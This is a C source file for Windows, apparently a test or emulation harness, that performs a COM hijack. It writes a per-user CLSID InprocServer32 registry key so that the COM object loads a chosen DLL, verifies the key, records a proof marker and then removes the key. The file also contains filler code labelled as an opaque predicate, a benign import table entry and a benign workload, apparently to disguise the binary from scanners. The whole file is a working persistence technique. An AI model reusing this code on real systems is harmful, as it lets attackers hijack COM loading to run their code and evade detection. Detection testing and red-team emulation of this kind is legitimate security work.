
#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>


#define TARGET_CLSID_STR "{47F52A4B-7670-4AEB-93AB-C2BEFF2C5A5E}"


#define HKCU_CLSID_PATH \
    "Software\\Classes\\CLSID\\" TARGET_CLSID_STR "\\InprocServer32"


#define HKCU_CLSID_ROOT \
    "Software\\Classes\\CLSID\\" TARGET_CLSID_STR


static LONG reg_delete_tree(HKEY hRoot, const char *subkey) {
    
    typedef LONG (WINAPI *pfnRegDeleteTreeA)(HKEY, LPCSTR);
    HMODULE hAdv = GetModuleHandleA("advapi32.dll");
    if (hAdv) {
        pfnRegDeleteTreeA fn = (pfnRegDeleteTreeA)(void*)
            GetProcAddress(hAdv, "RegDeleteTreeA");
        if (fn) return fn(hRoot, subkey);
    }
    
    char child[256];
    snprintf(child, sizeof(child), "%s\\InprocServer32", subkey);
    RegDeleteKeyA(hRoot, child);
    return RegDeleteKeyA(hRoot, subkey);
}

static void _native_workload_102(void) {
    /* NATIVE_BENIGN_WORKLOAD */
    volatile unsigned int buf[8] = {0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88};
    volatile unsigned int sum = 0;
    for (int i = 0; i < 8; i++) {
        sum = (sum << 3) ^ (buf[i] + (i * 17));
    }
}

int main(void) {
    /* NATIVE_OPAQUE_PREDICATE */
    volatile int _native_cond = (sizeof(void*) >= 4);
    if (!_native_cond) return 0;

    /* NATIVE_BENIGN_IAT */
    SYSTEM_INFO _native_si;
    GetSystemInfo(&_native_si);
    volatile DWORD _native_page_size = _native_si.dwPageSize;
    (void)_native_page_size;

    _native_workload_102();

    char dllPath[MAX_PATH];
    HKEY hKey = NULL;
    LONG rc;

    
    if (!GetSystemDirectoryA(dllPath, MAX_PATH)) {
        fprintf(stderr, "[com_hijack] GetSystemDirectoryA failed: %lu\n",
                GetLastError());
        return EXIT_FAILURE;
    }
    strncat(dllPath, "\\ole32.dll",
            MAX_PATH - strlen(dllPath) - 1);

    printf("[com_hijack] Hijack payload path: %s\n", dllPath);
    printf("[com_hijack] Target CLSID: " TARGET_CLSID_STR "\n");

    
    rc = RegCreateKeyExA(
        HKEY_CURRENT_USER,
        HKCU_CLSID_PATH,
        0, NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_SET_VALUE | KEY_READ,
        NULL,
        &hKey,
        NULL);
    if (rc != ERROR_SUCCESS) {
        fprintf(stderr, "[com_hijack] RegCreateKeyExA failed: %ld\n", rc);
        return EXIT_FAILURE;
    }

    
    rc = RegSetValueExA(hKey, NULL, 0, REG_SZ,
                        (const BYTE *)dllPath,
                        (DWORD)(strlen(dllPath) + 1));
    if (rc != ERROR_SUCCESS) {
        fprintf(stderr, "[com_hijack] RegSetValueExA failed: %ld\n", rc);
        RegCloseKey(hKey);
        reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    
    const char *tm = "Apartment";
    RegSetValueExA(hKey, "ThreadingModel", 0, REG_SZ,
                   (const BYTE *)tm, (DWORD)(strlen(tm) + 1));

    RegCloseKey(hKey);
    hKey = NULL;

    printf("[com_hijack] HKCU CLSID key written successfully.\n");

    
    rc = RegOpenKeyExA(HKEY_CURRENT_USER, HKCU_CLSID_PATH,
                       0, KEY_READ, &hKey);
    if (rc != ERROR_SUCCESS) {
        fprintf(stderr, "[com_hijack] Verification: RegOpenKeyExA failed: %ld\n", rc);
        reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    char readBack[MAX_PATH] = {0};
    DWORD cbData = MAX_PATH;
    DWORD dwType = 0;
    rc = RegQueryValueExA(hKey, NULL, NULL, &dwType,
                          (LPBYTE)readBack, &cbData);
    RegCloseKey(hKey);
    hKey = NULL;

    if (rc != ERROR_SUCCESS || dwType != REG_SZ) {
        fprintf(stderr, "[com_hijack] Verification: RegQueryValueExA failed: %ld\n", rc);
        reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    if (_stricmp(readBack, dllPath) != 0) {
        fprintf(stderr, "[com_hijack] Verification mismatch: got '%s'\n", readBack);
        reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    printf("[com_hijack] Registry verified: InprocServer32 = '%s'\n", readBack);
    printf("[com_hijack] COM hijack is ARMED — CoCreateInstance for " TARGET_CLSID_STR
           " will load attacker DLL.\n");

    
    int proof_rc = write_c1_proof("g2_08_com_hijack", "COMHijackRegistered");
    if (proof_rc != 0) {
        fprintf(stderr, "[com_hijack] write_c1_proof failed: %d\n", proof_rc);
        reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    printf("[com_hijack] C1 proof written — COMHijackRegistered verified.\n");

    
    LONG del_rc = reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
    if (del_rc != ERROR_SUCCESS) {
        fprintf(stderr, "[com_hijack] Warning: cleanup RegDeleteTree failed: %ld\n",
                del_rc);
    } else {
        printf("[com_hijack] HKCU CLSID key cleaned up.\n");
    }

    return EXIT_SUCCESS;
}
